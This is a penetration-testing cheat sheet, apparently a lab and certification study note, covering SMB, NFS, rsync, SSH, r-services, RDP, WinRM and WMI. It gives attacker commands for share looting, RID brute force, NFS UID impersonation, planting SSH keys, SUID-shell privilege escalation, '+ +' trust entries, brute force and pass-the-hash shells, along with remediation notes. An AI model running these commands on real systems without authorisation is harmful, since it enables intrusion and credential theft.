|`!<cmd>`|Run a command on **your own** machine without disconnecting (`!ls`, `!cat file`)|
|`help`|All commands|

Faster ways to grab and search a whole share:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
smbclient -N //<target>/notes -c 'recurse ON; prompt OFF; mget *'   # one-shot download
smbmap -H <target> -R notes                                       # recursive listing only
nxc smb <target> -u '' -p '' -M spider_plus                       # list every readable file on every share (JSON)

# Mount it, then search it like a local folder
sudo mkdir -p /mnt/smb && sudo mount -t cifs //<target>/notes /mnt/smb -o username=,password=
grep -riE "pass|user|key|secret" /mnt/smb
```

Look for: configs, scripts, backups, password files, KeePass databases, SSH keys, and **writable** shares.

> **A writable share is a foothold candidate:** with SambaCry on old Samba, a `magic script` setting (see the config table below), a share that's also a web folder, or a share where users open files you can replace.

#### Step 4 — RPC: users, groups, policy

`rpcclient` talks to the Windows RPC services that run over SMB (via `IPC$`). A null session often still answers.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
rpcclient -U "" -N <target>
```

|`rpcclient $>` query|Returns|
|---|---|
|`srvinfo`|Server name, OS version, server type|
|`enumdomains`|Domains/workgroups on the server|
|`querydominfo`|Domain name, user count, server role|
|`netshareenumall`|**All** shares including hidden ones, with their **local server paths**|
|`netsharegetinfo <share>`|One share's permissions (ACL)|
|`enumdomusers`|Usernames + **RIDs**|
|`queryuser <RID>`|One user's details — check **Description** (passwords get left there)|
|`querygroup <RID>`|Group name and member count|
|`querydispinfo`|Users with descriptions, all at once|
|`getdompwinfo`|Password policy (minimum length, complexity)|

> **Reading `netsharegetinfo`:** `SID: S-1-1-0` is **Everyone**. `Generic all access` for Everyone means anyone, including you, has full read/write control of that share.

**RID brute force** — if `enumdomusers` is blocked, `queryuser` often still works. Each account has a **RID** (relative ID): `500` = Administrator, `501` = Guest, **`1000+`** = normal users. Ask for every RID in a range and keep the ones that answer:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
for i in $(seq 500 1100); do
  rpcclient -N -U "" <target> -c "queryuser 0x$(printf '%x' $i)" 2>/dev/null \
    | grep -E "User Name|user_rid|group_rid" && echo
done

# if auth details are known
for i in $(seq 500 1100); do
  rpcclient -U 'username%password' <target> \
    -c "queryuser 0x$(printf '%x' $i)" 2>/dev/null \
    | grep -E "User Name|user_rid|group_rid" && echo
done

# Same result, faster tools:
nxc smb <target> -u '' -p '' --rid-brute
samrdump.py <target>
lookupsid.py anonymous@<target> -no-pass | grep SidTypeUser
```

Save every username to `users.txt` — it feeds password spraying and AS-REP roasting later.

#### Step 5 — enum4linux-ng (everything in one run)

Automates most of Steps 2–4: NetBIOS names, SMB dialects + signing, null/random-user sessions, domain info, OS, users, groups, shares and the password policy.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
# enum4linux-ng -A 10.129.216.20 -oY enum-results/e4l.yaml
enum4linux-ng -A <target> -oY <folder>/yaml name  # Kali: sudo apt install enum4linux-ng
```

Lines to look for in the output:

|Output|Meaning|
|---|---|
|`Server allows session using username '', password ''`|Null session works|
|`Server allows session using username '<random>'`|**Any** username is accepted as guest (`map to guest = bad user`)|
|`SMB 1.0: true`|SMBv1 enabled → check EternalBlue (Windows)|
|`SMB signing required: false`|Relayable|
|`lockout_threshold: None`|**No lockout** → password spraying won't lock accounts|
|`min_pw_length: 5`, `DOMAIN_PASSWORD_COMPLEX: false`|Weak policy → short/simple passwords likely|

> Automated tools sometimes miss or misreport things (see the smbmap example above). Use enum4linux-ng for the overview, then **confirm the important findings** with `smbclient` / `rpcclient`.

#### Once you have credentials

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc smb <target> -u <user> -p '<pass>' --shares     # new shares readable?
nxc smb <subnet>/24 -u <user> -p '<pass>'           # where else do they work? (Pwn3d! = local admin)
nxc smb <target> -u <user> -p '<pass>' -M spider_plus
```

`(Pwn3d!)` = local administrator → remote command execution with `psexec.py` / `smbexec.py` → [[0.8 lateral_movement]].

Readable shares? Search them for passwords: what to look for, the MANSPIDER passes, Snaffler → [[credentials]] §1 _Network shares_.

#### Samba config — dangerous settings

You'll see these when you read `/etc/samba/smb.conf` on a compromised host, or find the file in a share. (`grep -v "#\|;" /etc/samba/smb.conf` hides the comments.) Settings under `[global]` apply to every share; each `[sharename]` block can override them.

|Setting|Why it matters to you|
|---|---|
|`guest ok = yes`|Share opens without a password|
|`map to guest = bad user`|Unknown usernames are logged in as guest — any username works|
|`usershare allow guests = yes`|Users' own shares allow guests|
|`browseable = yes`|Share shows up in the share list|
|`read only = no` / `writable = yes`|You can upload/modify files|
|`create mask = 0777` / `directory mask = 0777`|Files you create are world-writable|
|`logon script = …`|Script run when users log in — writable = code runs as them|
|`magic script = …`|Samba **executes** a file with this name when it's closed after upload → writable share = **RCE**|
|`enable privileges = yes`|Honours privileges assigned to specific SIDs|

> **`smbstatus`** (run on the Samba server as root) shows who is connected, from which IP, to which share — useful later to spot active users on a host you control.

### NFS (111 / 2049)

NFS (Network File System) is the Linux/Unix equivalent of SMB: it shares folders over the network so they can be **mounted** as if they were local. You'll find it on Linux servers, NAS boxes and backup hosts.

The key thing to understand: **NFSv3 has no user authentication.** The server checks _which host_ you are (IP/subnet) and then simply trusts the **UID/GID your machine claims**. If a file belongs to UID 1000 and you create a local user with UID 1000, the server treats you as that user. Most NFS attacks come from that.

|Port|Service|
|---|---|
|**111** (TCP/UDP)|`rpcbind` — the RPC "phone book" that tells clients which port each RPC service uses (unrelated to Windows RPC on 135)|
|**2049** (TCP/UDP)|`nfs` itself|
|random high ports|`mountd`, `nlockmgr` — helpers for NFSv2/3 (listed by `rpcinfo`)|

|Version|What changes for you|
|---|---|
|NFSv2 / v3|Trusts client UID/GID → **impersonation works**. Needs rpcbind + mountd|
|NFSv4|Only port 2049. Can use real authentication (Kerberos, `sec=krb5`) — if it does, UID tricks don't work. Many v4 servers still use plain UID trust (`sec=sys`)|

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 111,2049 <target>            # rpcinfo script: every RPC service + port
sudo nmap -sV -p 111,2049 --script "nfs*" <target>  # exports, file listing, disk stats
rpcinfo -p <target>                                # same RPC list without nmap
```

Reading the `nfs*` output:

```
| nfs-showmount:
|_  /mnt/nfs 10.129.14.0/24                       ← export + who may mount it
| nfs-ls: Volume /mnt/nfs
|   access: Read Lookup NoModify NoExtend NoDelete NoExecute   ← what YOU can do
| PERMISSION  UID    GID    SIZE  FILENAME
| rw-r--r--   0      0      1872  id_rsa          ← owned by root (UID 0) — and readable
```

#### Step 2 — List the exports

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
showmount -e <target>
#   Export list for 10.129.14.128:
#   /mnt/nfs 10.129.14.0/24        ← any host in that subnet may mount it
#   /home    *                     ← * = ANY host
```

> **`showmount` returns nothing / errors** on NFSv4-only servers (there's no mountd to ask). Mount the root `/` instead, as in Step 3 — NFSv4 shows every export under it.

#### Step 3 — Mount it and look around

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
mkdir target-NFS
sudo mount -t nfs <target>:/mnt/nfs ./target-NFS -o nolock     # one export
sudo mount -t nfs <target>:/ ./target-NFS -o nolock            # NFSv4: everything at once
#   mount fails? force a version: -o nolock,vers=3   (or vers=4)

tree -a target-NFS
ls -la target-NFS/mnt/nfs        # names
ls -n  target-NFS/mnt/nfs        # numeric UID/GID ← trust THIS one
grep -riE "pass|key|secret" target-NFS 2>/dev/null

# when finished
sudo umount ./target-NFS
```

|Option|Why|
|---|---|
|`-t nfs`|Filesystem type|
|`-o nolock`|Skip NFS file locking (avoids hangs when the lock service isn't reachable)|
|`vers=3` / `vers=4`|Force a protocol version if the default fails|

> **`ls -l` names can lie.** The owner names are looked up in **your** `/etc/passwd`, not the server's: UID 1000 shows as _your_ UID-1000 user. Use `ls -n` and note the **numbers** — that's what you'll impersonate.

Look for: SSH keys, backups, scripts, configs, and whole **home directories** (`/home` exports are common).

#### Step 4 — "Permission denied"? Impersonate the owner's UID

Files you can't read are owned by a UID you aren't. Create a local user with that UID and read them as it:

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────

(sudo) ls -ln ./target-NFS/.   # the -n displays numeric user and group ids
(sudo) ls -n ./target-NFS   # e.g. drwx------ 1001 1001 cry0l1t3
sudo useradd -u 1001 -M nfsuser   # local user with the same UID (no home dir)
sudo -u nfsuser ls -la target-NFS/home/cry0l1t3   # now readable
sudo -u nfsuser cat target-NFS/home/cry0l1t3/.ssh/id_rsa
```

> **This works for every UID except 0.** With **`root_squash`** (the default), root on your machine is mapped to `nobody` on the share — so files owned by **root** stay off-limits, even though you're root locally. HTB's note about not being able to edit `backup.sh` "even as root" is exactly this.

#### Step 5 — Writable export → foothold or privesc

If you can **write** (as yourself or an impersonated UID), look at what the export _is_:

**A user's home directory → plant your SSH key** (the most common NFS foothold):

```bash
# ── ATTACKER MACHINE — acting as the home dir's owner UID ─────
ssh-keygen -t ed25519 -f nfs_key -N ''
sudo -u nfsuser mkdir -p target-NFS/home/cry0l1t3/.ssh
cat nfs_key.pub | sudo -u nfsuser tee -a target-NFS/home/cry0l1t3/.ssh/authorized_keys
sudo -u nfsuser chmod 700 target-NFS/home/cry0l1t3/.ssh
sudo -u nfsuser chmod 600 target-NFS/home/cry0l1t3/.ssh/authorized_keys
ssh -i nfs_key cry0l1t3@<target>
```

The files are created with the user's UID, so SSH accepts them as that user's own (see [[ssh]]).

**`no_root_squash` on the export → root on the target.** Your local root stays root on the share, so a SUID-root binary you create there runs as root on the target. Full steps → [[linux]] (Privesc → NFS).

**SUID shell as another user** (HTB's last example). If you already have a shell on the target as user A, and the export is mounted on the target too, you can become user B:

```bash
# ── ATTACKER MACHINE — as UID of user B ───────────────────────
sudo -u nfsuser cp /bin/bash target-NFS/mnt/nfs/bashB    # copy a shell into the share as B
sudo -u nfsuser chmod u+s target-NFS/mnt/nfs/bashB        # SUID bit → runs as B

# ── TARGET MACHINE — as user A, at the share's local path ─────
/mnt/nfs/bashB -p                                          # -p keeps the elevated UID → whoami = B
```

> Conditions: the share must be mounted **without `nosuid`** on the target (`mount | grep nfs`), and your copied `bash` must be compatible with the target's libraries. If it isn't, use the target's own bash: copy it from the target into the share first, then `chown`/`chmod` it from your side.

#### `/etc/exports` — what the options mean

Read it on a compromised host with `cat /etc/exports` (also `exportfs -v` as root). Format: `<folder> <who>(<options>)`.

```
/mnt/nfs   10.129.14.0/24(rw,sync,no_subtree_check)
/home      *(rw,no_root_squash,insecure)            ← three red flags
```

|Option|Meaning|Risk|
|---|---|---|
|`rw` / `ro`|Read-write / read-only|`rw` = you can plant files|
|`*` or a wide subnet as `<who>`|Who may mount|`*` = anyone who can reach it|
|`root_squash` (default)|Client root → `nobody`|Safe default|
|`no_root_squash`|Client root stays **root**|⚠️ SUID-root → privesc|
|`all_squash`|**Every** client UID → `nobody`|Blocks UID impersonation|
|`secure` (default)|Requests must come from source ports **< 1024** (i.e. root on the client)|Safe default|
|`insecure`|Requests from ports ≥ 1024 accepted — **non-root** users/tools on the client can talk to NFS|⚠️|
|`nohide`|A filesystem mounted _inside_ the export is shared too|⚠️ May expose more than intended|
|`sync` / `async`, `no_subtree_check`|Performance/consistency settings|None for you|

> **Report it:** exports to `*`, `no_root_squash`, and sensitive data (keys, backups) on exports are all findings. Remediation: restrict `<who>` to specific hosts, keep `root_squash`, use NFSv4 with Kerberos (`sec=krb5p`).

### Rsync (873)

Rsync copies and synchronises files — mostly for **backups and mirroring**. As a daemon on **TCP 873** it shares folders called **modules**, sometimes **without a password**. Backups are full of what you want: configs, `.ssh` folders, `.env` files, database dumps, source code.

> 📚 Deeper reference: HackTricks — _873 - Pentesting Rsync_.

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -p 873 --script rsync-list-modules <target>
#   873/tcp open  rsync  (protocol version 31)
```

> **`protocol version 31` is not the software version.** It's the rsync _protocol_ number, so you can't `searchsploit` it reliably. The real version only shows on the host (`rsync --version`) — check it once you have a shell. (Old rsync builds, before 3.4.0, have known memory-corruption CVEs from January 2025.)

#### Step 2 — List the modules (shares)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
rsync rsync://<target>/                       # list modules
rsync --contimeout=5 rsync://<target>:8730/   # non-standard port: put it after the IP
#   dev             Dev Tools
```

By hand with netcat — also tells you whether a module needs a password:

```bash
nc -nv <target> 873
#   @RSYNCD: 31.0          ← server greeting
#   @RSYNCD: 31.0          ← type this back (repeat its version)
#   #list                  ← type this → module list, then @RSYNCD: EXIT

nc -nv <target> 873
#   @RSYNCD: 31.0
#   @RSYNCD: 31.0
#   dev                    ← type a module name instead of #list
#   @RSYNCD: AUTHREQD ...  ← password required   ·   @RSYNCD: OK = open, no password
```

**Hidden modules.** A module set to `list = false` doesn't appear in the list but still works if you know its name. Guess common names:

```bash
for m in backup backups data home public www web dev files share; do
  printf '%-10s ' "$m"; timeout 8 rsync --contimeout=5 --list-only "rsync://<target>/$m/" 2>&1 | head -n1
done
```

|Reply|Meaning|
|---|---|
|A file listing (`drwxr-xr-x … .`)|**Exists and open**|
|`@ERROR: auth failed on module …` / password prompt|**Exists**, needs credentials|
|`@ERROR: access denied to … from …`|Exists, but **your IP isn't allowed** (`hosts allow`)|
|`@ERROR: Unknown module '…'`|Doesn't exist|

#### Step 3 — Look inside, then download

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
rsync -av --list-only rsync://<target>/dev          # list files (nothing downloaded)
#   -rw-r--r--   0 ... secrets.yaml
#   drwx------  54 ... .ssh                          ← SSH keys likely

rsync -av rsync://<target>/dev ./dev                 # download the whole module
grep -riE "pass|key|secret|token" ./dev
```

`-a` = archive (recurse, keep times/permissions) · `-v` = verbose · `--list-only` = just show.

**Module needs a password:**

```bash
rsync -av --list-only rsync://<user>@<target>/dev          # prompts for the password

echo '<pass>' > rsync.pass && chmod 600 rsync.pass          # non-interactive (scripts, loops)
rsync -av --password-file=./rsync.pass rsync://<user>@<target>/dev/ ./dev/
```

These are **rsync daemon accounts**, separate from the Linux/SSH users — but passwords are often reused, so try every credential you've found, and try rsync's passwords elsewhere. (`--password-file` is better than `RSYNC_PASSWORD=…`, which other processes can read from your environment.)

**Rsync over SSH** (no daemon on 873, but SSH works):

```bash
rsync -av -e ssh <user>@<target>:/path/ ./loot/
rsync -av -e "ssh -p 2222" <user>@<target>:/path/ ./loot/    # SSH on a non-standard port
```

#### Step 4 — Writable module? Test, then think about who reads it

**Test write access with a harmless file first:**

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
probe="rsync-write-test-$(date +%s)"; echo 'authorized security test' > /tmp/$probe
rsync -rtv --no-perms --no-owner --no-group /tmp/$probe rsync://<target>/dev/$probe
rsync --list-only rsync://<target>/dev/$probe        # it's there = writable
#   "ERROR: module is read only" = not writable
```

A write only matters if **something uses the files** in that folder. Work out what the module _is_:

|The module is…|Upload|Leads to|
|---|---|---|
|A **home folder** (you see `.ssh`, `.bashrc`)|your key into `.ssh/authorized_keys`|SSH in as that user|
|A **web root** (`index.php`, `wp-config.php`…)|a web shell|Code execution as the web user → [[shells]]|
|Used by a **root cron job / script** (backup, deploy)|a modified script|Root, when the job runs → [[linux]] §3.5|

Planting your SSH key (home-folder module):

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
ssh-keygen -t ed25519 -f rsync_key -N ''
rsync -av rsync://<target>/dev/.ssh/authorized_keys ./ 2>/dev/null   # grab the existing file, if any
cat rsync_key.pub >> authorized_keys                                  # APPEND — don't wipe the owner's keys
rsync -av authorized_keys rsync://<target>/dev/.ssh/
ssh -i rsync_key <user>@<target>                                      # user = owner of that home folder
```

> A writable module is only proof of **write access** — not code execution — until you've confirmed that a user, web server or job actually reads that file. Note every file you add, for cleanup and the report.

#### On a compromised host — config, secrets, privesc

```bash
# ── TARGET MACHINE ────────────────────────────────────────────
find /etc \( -name rsyncd.conf -o -name rsyncd.secrets \) 2>/dev/null
ps auxww | grep '[r]sync.*--daemon'          # running daemon — may point to a non-default config
cat /etc/rsyncd.conf
cat /etc/rsyncd.secrets 2>/dev/null          # plaintext user:password
rsync --version                              # real version
```

|Setting in `rsyncd.conf`|Why it matters|
|---|---|
|`[modulename]` + `path = …`|Each module and the folder it really shares|
|`read only = false`|Module is **writable**|
|no `auth users` line|**No password** needed|
|`secrets file = …`|Path to the **plaintext** password file|
|`list = false`|Hidden from `#list` — but still reachable by name|
|`uid = root` / `use chroot = no`|Daemon writes as root and isn't confined to the module folder — writable module = much bigger risk|
|`hosts allow = …`|Who may connect — missing = anyone|
|`pre-xfer exec` / `post-xfer exec`|Commands run on every transfer — writable script there = code execution|

> **Privesc angle:** a **root cron job running `rsync`** (backup scripts are common) that copies from or to a folder **you can write** can be turned against itself. Check `/etc/crontab` and scripts in `/opt`, `/usr/local/bin` for rsync lines → [[linux]] §3.5. `rsync` is also listed on GTFOBins (sudo/SUID shell via `-e`) → [[linux]] §3.2 / §3.3.

> **Report it:** anonymous (no-password) modules, writable modules, plaintext secrets files readable by normal users, and rsync daemon traffic being unencrypted (credentials and data go over the network in the clear).

---

## Remote Access

### SSH (22)

SSH is rarely the way in on its own: modern OpenSSH is hard to attack directly. Its value is (1) **telling you the OS**, (2) showing **which logins it accepts**, and (3) being where found **passwords and keys** pay off. Using keys and tunnels → [[ssh]].

#### Step 1 — Banner → version → OS

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nc -nv <target> 22
#   SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.3
sudo nmap -sV -sC -p 22 <target>
```

How to read the banner:

|Part|Meaning|
|---|---|
|`SSH-2.0`|Protocol **SSH-2 only** (normal)|
|`SSH-1.99`|Accepts **SSH-1 and SSH-2** — SSH-1 is broken (man-in-the-middle). Old server → report it|
|`OpenSSH_8.2p1`|Server version → `searchsploit openssh 8.2`|
|`Ubuntu-4ubuntu0.3`|Distro package → OS release. Search "_OpenSSH 8.2p1 Ubuntu launchpad_": 8.2p1 = **Ubuntu 20.04**|

> **OpenSSH < 7.7 → username enumeration** (CVE-2018-15473): the server answers differently for valid and invalid usernames. Useful for building `users.txt`; `searchsploit openssh 7.` lists the PoCs.

#### Step 2 — Which logins does it accept?

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -p 22 --script ssh-auth-methods --script-args ssh.user=root <target>
ssh -v <user>@<target> 2>&1 | grep "Authentications that can continue"
#   debug1: Authentications that can continue: publickey,password,keyboard-interactive
```

|Shows|Meaning for you|
|---|---|
|`password` / `keyboard-interactive`|Passwords work → found creds and (careful) brute force are options|
|`publickey` **only**|**Passwords are useless** — you need a private key (found on a share, NFS, LFI…)|

Force a password prompt (skip your keys — useful when testing creds or brute forcing):

```bash
ssh <user>@<target> -o PreferredAuthentications=password -o PubkeyAuthentication=no
```

#### Step 3 — Test credentials

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc ssh <target> -u users.txt -p '<found_password>'        # spray one password
hydra -L users.txt -P passwords.txt -t 4 ssh://<target>     # brute force: -t 4, SSH dislikes many parallel logins
ssh -i id_rsa <user>@<target>                               # found key (chmod 600 first)
```

People build passwords by adding numbers/symbols to the end of a word (`Summer2026!`). Wordlist rules that do the same → [[credentials]].

#### Step 4 — ssh-audit (crypto check — report findings)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo apt install ssh-audit                       # or: git clone https://github.com/jtesta/ssh-audit.git && cd ssh-audit && ./ssh-audit.py <target>
ssh-audit <target>
#   (gen) banner: SSH-2.0-OpenSSH_8.2p1 Ubuntu-4ubuntu0.3
#   (kex) ecdh-sha2-nistp256   -- [fail] using weak elliptic curves
#   (key) ssh-rsa (3072-bit)   -- [fail] using weak hashing algorithm
```

`[fail]` / `[warn]` lines are **weak algorithms** — real report findings, but they almost never give you access. Run it, note the results, move on.

#### `sshd_config` — dangerous settings (on a compromised host)

`/etc/ssh/sshd_config` plus `/etc/ssh/sshd_config.d/*.conf`. Read it with `grep -v "#" /etc/ssh/sshd_config | sed -r '/^\s*$/d'`.

|Setting|Why it matters to you|
|---|---|
|`PasswordAuthentication yes`|Passwords accepted → brute force / password reuse possible|
|`PermitEmptyPasswords yes`|Accounts with **no password** can log in|
|`PermitRootLogin yes`|**root** can log in directly with a password|
|`Protocol 1`|Obsolete, broken protocol version|
|`AllowTcpForwarding yes` / `PermitTunnel yes`|You can **tunnel/port-forward** through this host → [[pivoting]]|
|`X11Forwarding yes`|GUI forwarding; had a command-injection bug in OpenSSH 7.2p1|
|`DebianBanner yes`|Banner shows the distro version (info leak)|
|`AuthorizedKeysFile`|Where keys are read from — a writable custom path = plant your key|

### R-Services (512 / 513 / 514)

The **r-services** (`rsh`, `rlogin`, `rexec`, `rcp`) are the 1980s ancestors of SSH: remote login and commands between Unix hosts, **completely unencrypted**. They're rare today, but still turn up on old commercial Unix (Solaris, HP-UX, AIX) on internal networks.

**Why they're dangerous:** besides passwords, they accept **trust**: a host can be told "anyone logging in from host X as user Y may come in **without a password**". If that trust is configured too loosely, you just log in.

|Port|Daemon|Client command|Does|
|---|---|---|---|
|**512/tcp**|`rexecd`|`rexec`|Run a command — username + password (cleartext), unless trust overrides it|
|**513/tcp**|`rlogind`|`rlogin`|Interactive login (like telnet) — trust files skip the password|
|**514/tcp**|`rshd`|`rsh` / `rcp`|Run a command / copy files — **trust only, no password at all**|
|513/udp|`rwhod`|`rwho`|Broadcasts who's logged in where|

> **Exam relevance:** a short footprinting topic for **CPTS**. Unlikely on OSCP — but if 512–514 are open, test them: it takes a minute.

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -p 512,513,514 <target>
#   512/tcp open  exec?
#   513/tcp open  login?
#   514/tcp open  tcpwrapped        ← normal for rsh: it hangs up on Nmap's probes
```

The `?` and `tcpwrapped` are expected — Nmap can't fully fingerprint these. Open ports are enough to try Step 2.

#### Step 2 — Try to log in through a trust entry

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo apt install rsh-client                 # provides rlogin / rsh / rcp (package names vary by distro)

rlogin <target> -l htb-student              # -l = the REMOTE username to log in as
rsh <target> -l htb-student id              # run one command
#   success = shell / command output with NO password prompt
```

Try every username you know (`root`, users from SMTP/SNMP/SMB enumeration, the `htb-student`-style lab user).

**How the trust files work** — this is what decides whether that worked:

|File|Scope|
|---|---|
|`/etc/hosts.equiv`|Global: trusted hosts/users for **all** accounts on the system|
|`~/.rhosts`|Per user: who may log in **as this user**|

Each line is `<host> <user>` (hosts.equiv) or `<user> <host>`-style pairs, and **`+` means "anything"**:

```
htb-student   10.0.17.5      ← user htb-student from 10.0.17.5 only
+             10.0.17.10     ← ANY user from 10.0.17.10
+             +              ← ANYONE from ANYWHERE  → passwordless login for all
```

> Some setups also check your **local** username: if the line names `htb-student`, create a local user of that name on your machine (`sudo useradd -m htb-student`, then run `rlogin` as it).

> **Writable home folder** (via NFS, rsync, SMB…)? Put a `.rhosts` containing `+ +` there, then `rlogin` as that user. Note it for cleanup.

#### Step 3 — See who's logged in (usernames for later)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
rwho                       # sessions announced on the local network (UDP 513 broadcasts)
#   root          web01:pts/0      Dec  2 21:34
#   htb-student   workstn01:tty1   Dec  2 19:57
rusers -al <target>        # detailed list for one host (needs rusersd on the target)
```

Every name here goes into `users.txt`; `root` logged in on `web01` tells you where an admin is active.

> **Report it:** r-services enabled at all (cleartext), and any `+` entry in `hosts.equiv` / `.rhosts`. Remediation: disable them and use SSH.

### Windows remote management — which one to use

Three built-in ways to control a Windows host remotely. All three need **valid credentials** — their value is that a password or hash you found elsewhere turns into a **session or shell**.

||RDP|WinRM|WMI|
|---|---|---|---|
|Port|**3389**|**5985** (HTTP) / **5986** (HTTPS)|**135** + a random high port (and 445 for wmiexec output)|
|You get|Full **desktop** (GUI)|**PowerShell** shell|Run **commands** (semi-interactive shell)|
|Who's allowed (by default)|_Remote Desktop Users_ or _Administrators_|_Remote Management Users_ or _Administrators_|Usually **local admin**|
|Your tool|`xfreerdp`|`evil-winrm`|`wmiexec.py`|
|Test creds first|`nxc rdp`|`nxc winrm`|`nxc wmi`|

> **Got a credential? Test all three** — a user who can't RDP may still be allowed WinRM, and vice versa → [[netexec]].

### RDP (3389)

Remote Desktop gives you the Windows **graphical desktop**. Installed on every Windows server; often enabled.

#### Step 1 — Scan it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 3389 --script "rdp*" <target>
```

```
3389/tcp open  ms-wbt-server Microsoft Terminal Services
| rdp-enum-encryption:
|   Security layer
|     CredSSP (NLA): SUCCESS                  ← NLA on: you must log in BEFORE you see a desktop
| rdp-ntlm-info:
|   NetBIOS_Computer_Name: ILF-SQL-01         ← hostname
|   DNS_Domain_Name: ILF-SQL-01               ← same as hostname = WORKGROUP, not domain-joined
|_  Product_Version: 10.0.17763               ← Windows build (17763 = Server 2019 / Win10 1809)
```

- **NLA** (Network Level Authentication) = the server checks your credentials **before** opening a session. It's the default. With **no NLA**, the login screen is shown to anyone — note it as a finding.
- **`rdp-ntlm-info`** leaks hostname, domain and OS build **without credentials** — works on any Windows host with 3389 open.

> **Stealth note:** Nmap's RDP probe sends a cookie `mstshash=nmap` that EDR and threat hunters can spot. On a hardened network, scan RDP sparingly.

#### Step 2 — Check the encryption settings (report findings)

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo cpan Encoding::BER                                           # one-time Perl dependency
git clone https://github.com/CiscoCXSecurity/rdp-sec-check.git && cd rdp-sec-check
./rdp-sec-check.pl <target>
#   supports PROTOCOL_HYBRID: TRUE    ← CredSSP/NLA only = good
#   supports PROTOCOL_RDP   : TRUE    ← old "RDP Security" accepted = finding
#   ENCRYPTION_METHOD_40BIT : TRUE    ← weak encryption = finding
```

Like `ssh-audit`: findings for the report, not a way in.

#### Step 3 — Test credentials, then connect

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc rdp <target> -u <user> -p '<pass>'                         # [+] = valid · (Pwn3d!) = can log in
xfreerdp /v:<target> /u:<user> /p:'<pass>' /cert:ignore /dynamic-resolution +clipboard
xfreerdp /v:<target> /u:<user> /p:'<pass>' /d:<DOMAIN> /cert:ignore          # domain account
xfreerdp /v:<target> /u:<user> /p:'<pass>' /cert:ignore /drive:loot,/tmp/loot # share a local folder
#   newer Kali ships FreeRDP 3 as  xfreerdp3  — same options
#   alternatives: rdesktop <target> · remmina (GUI)
```

|Option|Does|
|---|---|
|`/cert:ignore`|Skip the certificate prompt (self-signed certs are the default)|
|`/dynamic-resolution`|Window resizes properly|
|`+clipboard`|Copy/paste between your machine and the target|
|`/drive:<name>,<path>`|Your folder appears in the target's Explorer as `\\tsclient\<name>` — easy file transfer|

> **"CERTIFICATE NAME MISMATCH" / "self signed certificate"** is normal: the certificate is made out to the hostname (`ILF-SQL-01`) and you connected by IP. Accept it (or `/cert:ignore`).

> **Pass-the-hash over RDP** (`/pth:<NT_hash>`) only works if the target has **Restricted Admin mode** enabled — usually it doesn't. Use the hash with WinRM or WMI instead, or turn it on if you're already admin → [[0.8 lateral_movement#Step 4 — RDP with a hash (xfreerdp)|PtH Step 4]].

> **Brute force** (`hydra rdp://…`) is slow and locks accounts — only with a known policy → [[credentials]]. BlueKeep / MSF scanners → see the note above about OSCP Metasploit limits; BlueKeep can crash the target.

### WinRM (5985 / 5986)

Windows Remote Management = remote **PowerShell**. On by default on Windows Server 2012 and later; must be enabled on Windows 10/11.

#### Step 1 — Recognise it

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
sudo nmap -sV -sC -p 5985,5986 <target>
#   5985/tcp open  http  Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
#   |_http-title: Not Found
```

> **Beginner trap:** Nmap calls it `http` with a "Not Found" page. That's **not** a website to brute-force — port **5985 + Microsoft-HTTPAPI/2.0 = WinRM**. (5986 is the same over HTTPS — less common.)

#### Step 2 — Test credentials, then get a shell

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc winrm <target> -u <user> -p '<pass>'          # (Pwn3d!) = you can get a shell
evil-winrm -i <target> -u <user> -p '<pass>'      # password
evil-winrm -i <target> -u <user> -H <NT_hash>     # pass-the-hash
evil-winrm -i <target> -u <user> -p '<pass>' -S   # -S = SSL, for 5986
#   *Evil-WinRM* PS C:\Users\cry0l1t3\Documents>   ← PowerShell on the target
```

Inside evil-winrm:

|Command|Does|
|---|---|
|`upload /local/file.exe`|Copy a file **to** the target (current folder)|
|`download C:\path\file`|Copy a file **back** to you|
|`menu`|Built-in extras|

> No `(Pwn3d!)` with valid creds? The user isn't in _Remote Management Users_ / _Administrators_ — try RDP and SMB instead.

From a Windows machine you already control: `Test-WSMan <host>` checks WinRM is reachable; `Enter-PSSession -ComputerName <host> -Credential <user>` opens a session → [[0.8 lateral_movement]].

### WMI (135)

Windows Management Instrumentation reads and changes almost every Windows setting, and can **start processes** — so with admin credentials it runs commands remotely. The connection starts on **TCP 135** and then moves to a **random high port**.

```bash
# ── ATTACKER MACHINE ──────────────────────────────────────────
nxc wmi <target> -u <user> -p '<pass>'                              # valid / (Pwn3d!) = admin
wmiexec.py <user>:'<pass>'@<target> "hostname"                     # one command
wmiexec.py <user>:'<pass>'@<target>                                # semi-interactive shell
wmiexec.py <DOMAIN>/<user>@<target> -hashes :<NT_hash>             # pass-the-hash
#   Kali: impacket-wmiexec  ·  HTB path: /usr/share/doc/python3-impacket/examples/wmiexec.py
```

> **`rpc_s_access_denied` = valid creds, but not local admin.**
> 
